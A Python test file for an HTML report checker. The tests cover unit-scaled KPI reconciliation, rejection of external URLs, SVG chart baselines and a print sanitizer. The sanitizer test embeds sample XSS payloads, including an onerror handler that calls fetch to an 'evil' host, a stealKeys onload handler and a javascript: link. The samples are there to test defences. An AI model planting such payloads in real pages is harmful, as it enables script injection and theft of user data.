"""Tests for Ticket 06: Scale-Aware HTML Post-Write Gate (`post_write_html.py`) & `_verify_report_html` RPC."""

from __future__ import annotations

import builtins
from pathlib import Path
from typing import Any

import pytest

from sheetlens_engine.post_write_html import sanitize_html_for_print, verify_report_html
from sheetlens_engine.session import SessionContext
from sheetlens_engine.worker import handle_request
import fixture_builder as fb


def _sample_snapshots() -> list[dict[str, Any]]:
    return [
        {
            "query_id": "q_01",
            "total_rows": 3,
            "truncated": False,
            "columns": [
                {"name": "region", "type": "VARCHAR"},
                {"name": "revenue", "type": "DOUBLE"},
                {"name": "growth_rate", "type": "DOUBLE"},
                {"name": "profit_delta", "type": "DOUBLE"},
            ],
            "rows": [
                {"region": "华东", "revenue": 41_500_000, "growth_rate": 0.235, "profit_delta": 3_200_000},
                {"region": "华南", "revenue": 15_500_000, "growth_rate": 0.142, "profit_delta": 850_000},
                {"region": "华北", "revenue": 10_000_000, "growth_rate": -0.048, "profit_delta": -1_250_000},
            ],
        },
        {
            "query_id": "q_02",
            "total_rows": 1,
            "truncated": False,
            "columns": [
                {"name": "total_revenue", "type": "DOUBLE"},
                {"name": "margin_pct", "type": "DOUBLE"},
            ],
            "rows": [
                {"total_revenue": 67_000_000, "margin_pct": 0.2354},
            ],
        },
    ]


def _wrap_report(body: str, extra_head: str = "") -> str:
    return f"""<!DOCTYPE html>
<html lang="zh-CN">
<head>
  <meta charset="utf-8" />
  <title>Q4 Executive Evidence Report</title>
  {extra_head}
  <style>
    /* Design Plan
     * 1. Palette: #FAF8F5 canvas, #FFFFFF cards, #1C2536 ink, #0F4C81 accent, #C0392B alert
     * 2. Typography: Offline system CJK + Latin sans with tabular-nums
     * 3. Layout: Conclusion-first hero + KPI band
     * 4. Chart Grammar: Zero-baseline inline SVG bars
     * 5. Style: Executive memo
     */
    :root {{ --bg: #FAF8F5; --ink: #1C2536; --accent: #0F4C81; }}
    body {{ background: var(--bg); color: var(--ink); }}
    @media print {{ .card {{ break-inside: avoid; }} }}
  </style>
</head>
<body>
  {body}
  <details class="audit-appendix">
    <summary>审计附录与口径声明</summary>
    <p>引用查询句柄：q_01, q_02。</p>
  </details>
</body>
</html>"""


def _valid_svg() -> str:
    return """<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 600 220" data-chart-type="horizontal_bar" data-baseline="0" data-query-ref="q_01">
      <line x1="100" y1="10" x2="100" y2="190" stroke="#cbd5e1" />
      <text class="axis-tick" x="100" y="205">0</text>
      <text class="axis-tick" x="300" y="205">2000</text>
      <text class="axis-tick" x="500" y="205">4000</text>
      <rect x="100" y="20" width="415" height="32" fill="#0F4C81" data-value="41500000" />
      <rect x="100" y="70" width="155" height="32" fill="#3B82F6" data-value="15500000" />
      <rect x="100" y="120" width="100" height="32" fill="#C0392B" data-value="10000000" />
    </svg>"""


class TestScaleAwareNumericAndUnitReconciliation:
    def test_accepts_valid_chinese_and_english_unit_scaling_and_negative_parity(self) -> None:
        body = f"""
        <section class="kpis">
          <div class="card">
            <div class="kpi-label">总营收（万）</div>
            <div class="kpi-value" data-kpi="rev_wan" data-query-ref="q_02" data-raw-value="67000000">6,700 万</div>
          </div>
          <div class="card">
            <div class="kpi-label">总营收（亿）</div>
            <div class="kpi-value" data-kpi="rev_yi" data-query-ref="q_02" data-raw-value="67000000">¥0.67 亿</div>
          </div>
          <div class="card">
            <div class="kpi-label">总营收（千）</div>
            <div class="kpi-value" data-kpi="rev_k" data-query-ref="q_02" data-raw-value="67000000">67,000 K</div>
          </div>
          <div class="card">
            <div class="kpi-label">总营收（W）</div>
            <div class="kpi-value" data-kpi="rev_w" data-query-ref="q_02" data-raw-value="67000000">6,700W</div>
          </div>
          <div class="card">
            <div class="kpi-label">华东增速</div>
            <div class="kpi-value" data-kpi="east_growth" data-query-ref="q_01" data-raw-value="0.235">+23.5%</div>
          </div>
          <div class="card">
            <div class="kpi-label">综合毛利率（四舍五入）</div>
            <div class="kpi-value" data-kpi="margin" data-query-ref="q_02" data-raw-value="0.2354">23.5%</div>
          </div>
          <div class="card">
            <div class="kpi-label">华北利润变动</div>
            <div class="kpi-value" data-kpi="north_profit" data-query-ref="q_01" data-raw-value="-1250000">-125 万</div>
          </div>
          <div class="card">
            <div class="kpi-label">华北增速</div>
            <div class="kpi-value" data-kpi="north_growth" data-query-ref="q_01" data-raw-value="-0.048">−4.8%</div>
          </div>
          <div class="card">
            <div class="kpi-label">总营收（万元）</div>
            <div class="kpi-value" data-kpi="adjacent_label" data-query-ref="q_02" data-raw-value="67000000">6,700</div>
          </div>
          <div class="card">
            <div class="kpi-label">华东营收精确引用</div>
            <div class="kpi-value" data-kpi="cell_ref" data-cell-ref="q_01[0].revenue">4,150 万</div>
          </div>
        </section>
        {_valid_svg()}
        """
        res = verify_report_html(
            _wrap_report(body),
            query_snapshots=_sample_snapshots(),
            run_visual_check=False,
        )
        assert res["passed"] is True, res["issues"]
        assert res["status"] == "PASS"
        assert res["metrics"]["bound_metric_count"] >= 10
        assert res["metrics"]["unbound_kpi_count"] == 0
        assert res["metrics"]["external_url_count"] == 0

    def test_rejects_missing_unit_10000x_scaling_error_even_when_other_card_has_wan(self) -> None:
        body = f"""
        <section class="kpis">
          <div class="card">
            <div class="kpi-label">合法卡片</div>
            <div class="kpi-value" data-kpi="ok" data-query-ref="q_01" data-raw-value="41500000">4,150 万</div>
          </div>
          <div class="card">
            <div class="kpi-label">总营收</div>
            <div class="kpi-value" data-kpi="missing_unit" data-query-ref="q_02" data-raw-value="67000000">6,700</div>
          </div>
        </section>
        {_valid_svg()}
        """
        res = verify_report_html(
            _wrap_report(body),
            query_snapshots=_sample_snapshots(),
            run_visual_check=False,
        )
        assert res["passed"] is False
        codes = {i["code"] for i in res["issues"] if i["severity"] == "error"}
        assert "DISPLAY_VALUE_MISMATCH" in codes

    def test_rejects_missing_percent_token_for_ratio(self) -> None:
        body = f"""
        <div class="kpi-value" data-kpi="g" data-query-ref="q_01" data-raw-value="0.235">23.5</div>
        {_valid_svg()}
        """
        res = verify_report_html(
            _wrap_report(body),
            query_snapshots=_sample_snapshots(),
            run_visual_check=False,
        )
        assert res["passed"] is False
        assert any(i["code"] == "DISPLAY_VALUE_MISMATCH" for i in res["issues"])

    def test_rejects_sign_mismatch_both_directions(self) -> None:
        body_neg_shown_pos = f"""
        <div class="kpi-value" data-kpi="neg_flip" data-query-ref="q_01" data-raw-value="-1250000">125 万</div>
        {_valid_svg()}
        """
        res1 = verify_report_html(
            _wrap_report(body_neg_shown_pos),
            query_snapshots=_sample_snapshots(),
            run_visual_check=False,
        )
        assert res1["passed"] is False
        assert any(i["code"] == "SIGN_MISMATCH" for i in res1["issues"])

        body_pos_shown_neg = f"""
        <div class="kpi-value" data-kpi="pos_flip" data-query-ref="q_02" data-raw-value="67000000">-6,700 万</div>
        {_valid_svg()}
        """
        res2 = verify_report_html(
            _wrap_report(body_pos_shown_neg),
            query_snapshots=_sample_snapshots(),
            run_visual_check=False,
        )
        assert res2["passed"] is False
        assert any(i["code"] == "SIGN_MISMATCH" for i in res2["issues"])

    def test_rejects_fabricated_raw_value_unknown_query_ref_and_invalid_cell_ref(self) -> None:
        body = f"""
        <div class="kpi-value" data-kpi="fab" data-query-ref="q_02" data-raw-value="88888888">8,889 万</div>
        <div class="kpi-value" data-kpi="unk" data-query-ref="q_99" data-raw-value="100">100</div>
        <div class="kpi-value" data-kpi="bad_cell" data-cell-ref="q_01[9].revenue">100</div>
        {_valid_svg()}
        """
        res = verify_report_html(
            _wrap_report(body),
            query_snapshots=_sample_snapshots(),
            run_visual_check=False,
        )
        assert res["passed"] is False
        codes = {i["code"] for i in res["issues"] if i["severity"] == "error"}
        assert "RAW_VALUE_MISMATCH" in codes
        assert "UNKNOWN_QUERY_REF" in codes
        assert "CELL_REF_INVALID" in codes

    def test_enforces_kpi_coverage_and_minimum_one_ledger_binding(self) -> None:
        # Unbound KPI card alongside a bound one -> must fail UNBOUND_KPI
        body_unbound = f"""
        <div class="kpi-value" data-kpi="ok" data-query-ref="q_02" data-raw-value="67000000">6,700 万</div>
        <div class="kpi-value">9,999 万</div>
        {_valid_svg()}
        """
        res1 = verify_report_html(
            _wrap_report(body_unbound),
            query_snapshots=_sample_snapshots(),
            run_visual_check=False,
        )
        assert res1["passed"] is False
        assert any(i["code"] == "UNBOUND_KPI" for i in res1["issues"])
        assert res1["metrics"]["unbound_kpi_count"] == 1

        # Zero ledger bindings anywhere -> must fail NO_LEDGER_BINDINGS
        body_zero = f"<p>Just prose without any verified figures.</p>{_valid_svg()}"
        res2 = verify_report_html(
            _wrap_report(body_zero),
            query_snapshots=_sample_snapshots(),
            run_visual_check=False,
        )
        assert res2["passed"] is False
        assert any(i["code"] == "NO_LEDGER_BINDINGS" for i in res2["issues"])

    def test_accepts_accounting_parens_pp_tokens_adjacent_unit_suffix_and_kpi_wrapper(self) -> None:
        body = f"""
        <div class="kpi-card" data-kpi="rev_wrap">
          <span class="kpi-value" data-query-ref="q_02" data-raw-value="67000000">6,700</span>
          <span class="kpi-unit">万</span>
        </div>
        <div class="card">
          <div class="kpi-value" data-kpi="acct_neg" data-query-ref="q_01" data-raw-value="-1250000">(125 万)</div>
        </div>
        <div class="card">
          <div class="kpi-value" data-kpi="pp_val" data-query-ref="q_01" data-raw-value="0.235">23.5 pp</div>
        </div>
        <div class="card">
          <div class="kpi-value" data-kpi="zh_pp" data-query-ref="q_01" data-raw-value="0.142">14.2 个百分点</div>
        </div>
        {_valid_svg()}
        """
        res = verify_report_html(
            _wrap_report(body),
            query_snapshots=_sample_snapshots(),
            run_visual_check=False,
        )
        assert res["passed"] is True, res["issues"]
        assert res["metrics"]["unbound_kpi_count"] == 0


class TestOfflineSelfContainmentAndStructuralHonesty:
    def test_rejects_external_urls_across_scripts_links_images_iframes_and_css(self) -> None:
        extra_head = """
        <link rel="stylesheet" href="https://cdn.example.com/theme.css" />
        <script src="https://cdn.example.com/chart.min.js"></script>
        <style>
          @import url("https://fonts.googleapis.com/css2?family=Inter");
          .banner { background-image: url(http://static.example.com/bg.png); }
        </style>
        """
        body = f"""
        <div class="kpi-value" data-kpi="ok" data-query-ref="q_02" data-raw-value="67000000">6,700 万</div>
        <img src="https://cdn.example.com/logo.png" alt="logo" />
        <iframe src="https://evil.example.com/embed"></iframe>
        <video><source src="https://cdn.example.com/demo.mp4" /></video>
        {_valid_svg()}
        """
        res = verify_report_html(
            _wrap_report(body, extra_head=extra_head),
            query_snapshots=_sample_snapshots(),
            run_visual_check=False,
        )
        assert res["passed"] is False
        assert any(i["code"] == "EXTERNAL_URL_FORBIDDEN" for i in res["issues"])
        assert res["metrics"]["external_url_count"] >= 6

    def test_checks_svg_viewbox_bar_zero_baseline_forbidden_literals_and_audit_appendix(self) -> None:
        # 1. Missing viewBox + truncated Y-axis bar chart + NaN + missing <details>
        bad_html = """<!DOCTYPE html><html><head><style>
          /* Design Plan */ :root { --bg: #fff; } @media print { .c { break-inside: avoid; } }
        </style></head><body>
          <div class="kpi-value" data-kpi="ok" data-query-ref="q_02" data-raw-value="67000000">6,700 万</div>
          <svg><rect x="0" y="0" width="20" height="20" /></svg>
          <svg viewBox="0 0 400 200" data-chart-type="bar" data-y-min="50">
            <text class="axis-tick" x="30" y="180">50</text>
            <text class="axis-tick" x="30" y="120">60</text>
            <text class="axis-tick" x="30" y="60">70</text>
            <rect x="60" y="140" width="40" height="40" />
            <rect x="140" y="60" width="40" height="120" />
          </svg>
          <p>Computed ratio: NaN (or undefined / None)</p>
        </body></html>"""
        res = verify_report_html(
            bad_html,
            query_snapshots=_sample_snapshots(),
            run_visual_check=False,
        )
        assert res["passed"] is False
        codes = {i["code"] for i in res["issues"] if i["severity"] == "error"}
        assert "SVG_MISSING_VIEWBOX" in codes
        assert "SVG_BAR_NONZERO_BASELINE" in codes
        assert "FORBIDDEN_LITERAL_TOKEN" in codes
        assert "MISSING_AUDIT_APPENDIX" in codes

    def test_detects_nonzero_bar_baseline_from_truncated_axis_ticks_without_data_attr(self) -> None:
        body = """
        <div class="kpi-value" data-kpi="ok" data-query-ref="q_02" data-raw-value="67000000">6,700 万</div>
        <svg viewBox="0 0 400 220">
          <text class="tick" x="40" y="180">80</text>
          <text class="tick" x="40" y="120">90</text>
          <text class="tick" x="40" y="60">100</text>
          <rect x="80" y="140" width="40" height="40" fill="#0F4C81" />
          <rect x="160" y="60" width="40" height="120" fill="#0F4C81" />
        </svg>
        """
        res = verify_report_html(
            _wrap_report(body),
            query_snapshots=_sample_snapshots(),
            run_visual_check=False,
        )
        assert res["passed"] is False
        assert any(i["code"] == "SVG_BAR_NONZERO_BASELINE" for i in res["issues"])

    def test_detects_nonzero_bar_baseline_from_disproportional_bar_heights(self) -> None:
        body = """
        <div class="kpi-value" data-kpi="ok" data-query-ref="q_02" data-raw-value="67000000">6,700 万</div>
        <svg viewBox="0 0 400 220" data-chart-type="bar">
          <rect x="80" y="180" width="40" height="10" fill="#0F4C81" data-value="100" />
          <rect x="160" y="90" width="40" height="100" fill="#0F4C81" data-value="120" />
        </svg>
        """
        res = verify_report_html(
            _wrap_report(body),
            query_snapshots=_sample_snapshots(),
            run_visual_check=False,
        )
        assert res["passed"] is False
        assert any(i["code"] == "SVG_BAR_NONZERO_BASELINE" for i in res["issues"])

    def test_skips_playwright_gracefully_with_explicit_disclosure_when_not_installed(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        real_import = builtins.__import__

        def fake_import(name: str, *args: Any, **kwargs: Any) -> Any:
            if name == "playwright" or name.startswith("playwright."):
                raise ImportError("No module named 'playwright'")
            return real_import(name, *args, **kwargs)

        monkeypatch.setattr(builtins, "__import__", fake_import)

        body = f"""
        <div class="kpi-value" data-kpi="ok" data-query-ref="q_02" data-raw-value="67000000">6,700 万</div>
        {_valid_svg()}
        """
        res = verify_report_html(
            _wrap_report(body),
            query_snapshots=_sample_snapshots(),
            run_visual_check=True,
        )
        assert res["passed"] is True
        assert res["visual_check"] == "skipped_playwright_not_installed"
        assert res["metrics"]["visual_check"] == "skipped_playwright_not_installed"


class TestWorkerRpcAndPrintSanitizer:
    def test_internal_verify_report_html_rpc_reconciles_directly_against_duckdb_query_cache(
        self, tmp_path: Path
    ) -> None:
        wb_path = fb.build_clean_xlsx(tmp_path / "clean.xlsx")
        session_dir = tmp_path / "session"
        with SessionContext(session_dir, wb_path) as ctx:
            norm = handle_request(
                {
                    "id": 1,
                    "method": "normalize_region",
                    "params": {"sheet": "Clean", "data_range": "A1:B4", "table_name": "sales"},
                },
                ctx,
            )
            assert norm["result"]["status"] == "ok"

            q_res = handle_request(
                {
                    "id": 2,
                    "method": "query_canonical",
                    "params": {"sql": "SELECT region, amount, 0.235 AS growth_rate FROM sales ORDER BY amount DESC"},
                    "runtime": {"allowed_tables": ["sales"]},
                },
                ctx,
            )
            assert q_res["result"]["status"] == "ok"
            qid = q_res["result"]["data"]["query_id"]
            assert qid == "q_01"

            # Valid HTML referencing q_01 without passing query_snapshots -> resolves from DuckDB (including Decimal)!
            valid_html = _wrap_report(
                f"""
                <div class="kpi-value" data-kpi="east" data-query-ref="q_01" data-raw-value="30">30</div>
                <div class="kpi-value" data-kpi="sum" data-query-ref="q_01" data-raw-value="60.5">60.5</div>
                <div class="kpi-value" data-kpi="growth" data-query-ref="q_01" data-raw-value="0.235">23.5%</div>
                <div class="kpi-value" data-kpi="cell" data-cell-ref="q_01[0].amount">30</div>
                {_valid_svg()}
                """
            )
            ok_frame = handle_request(
                {
                    "id": 3,
                    "method": "_verify_report_html",
                    "params": {"html": valid_html, "run_visual_check": False},
                },
                ctx,
            )
            assert ok_frame["result"]["status"] == "ok"
            assert ok_frame["result"]["data"]["passed"] is True
            assert ok_frame["result"]["data"]["status"] == "PASS"

            # Fabricated value fails against DuckDB query cache!
            bad_html = _wrap_report(
                f"""
                <div class="kpi-value" data-kpi="fake" data-query-ref="q_01" data-raw-value="999">999</div>
                {_valid_svg()}
                """
            )
            fail_frame = handle_request(
                {
                    "id": 4,
                    "method": "_verify_report_html",
                    "params": {"html": bad_html, "run_visual_check": False},
                },
                ctx,
            )
            assert fail_frame["result"]["status"] == "ok"
            assert fail_frame["result"]["data"]["passed"] is False
            assert any(i["code"] == "RAW_VALUE_MISMATCH" for i in fail_frame["result"]["data"]["issues"])

    def test_sanitize_html_for_print_strips_scripts_event_handlers_and_javascript_urls(self) -> None:
        dirty = """<!DOCTYPE html><html><head><style>body{color:#111;}</style></head>
        <body onload="stealKeys()">
          <h1 onclick="alert(1)" ONMOUSEOVER='x()'>Report</h1>
          <a href="javascript:alert(2)">Bad Link</a>
          <img src="data:image/png;base64,abc" onerror=fetch('http://evil') />
          <svg viewBox="0 0 100 50"><rect width="50" height="20" onclick="jump()" /></svg>
          <script type="application/json">{"secret":1}</script>
          <script>window.parent.postMessage({type:"x"},"*");</script>
        </body></html>"""
        cleaned = sanitize_html_for_print(dirty)
        assert "<script" not in cleaned.lower()
        assert "onload=" not in cleaned.lower()
        assert "onclick=" not in cleaned.lower()
        assert "onmouseover=" not in cleaned.lower()
        assert "onerror=" not in cleaned.lower()
        assert "javascript:" not in cleaned.lower()
        assert "stealKeys" not in cleaned
        assert "<style>body{color:#111;}</style>" in cleaned
        assert "<svg viewBox=\"0 0 100 50\">" in cleaned

    def test_horizontal_bar_chart_with_zero_x_axis_and_right_aligned_value_labels_passes(self) -> None:
        svg = """
        <svg viewBox="0 0 560 220" width="560" height="220">
          <rect x="80" y="30" width="380" height="28" fill="#0f766e" />
          <rect x="80" y="80" width="310" height="28" fill="#0f766e" />
          <rect x="80" y="130" width="360" height="28" fill="#1d4ed8" />
          <text x="510" y="48">97.4%</text>
          <text x="510" y="98">77.9%</text>
          <text x="510" y="148">92.6%</text>
          <text x="80" y="195">0%</text>
          <text x="275" y="195">50%</text>
          <text x="470" y="195">100%</text>
        </svg>
        """
        body = f"""
        <div class="kpi-value" data-kpi="rev" data-query-ref="q_02" data-raw-value="67000000">6,700 万</div>
        {svg}
        """
        res = verify_report_html(
            _wrap_report(body),
            query_snapshots=_sample_snapshots(),
            run_visual_check=False,
        )
        assert res["passed"] is True, res["issues"]

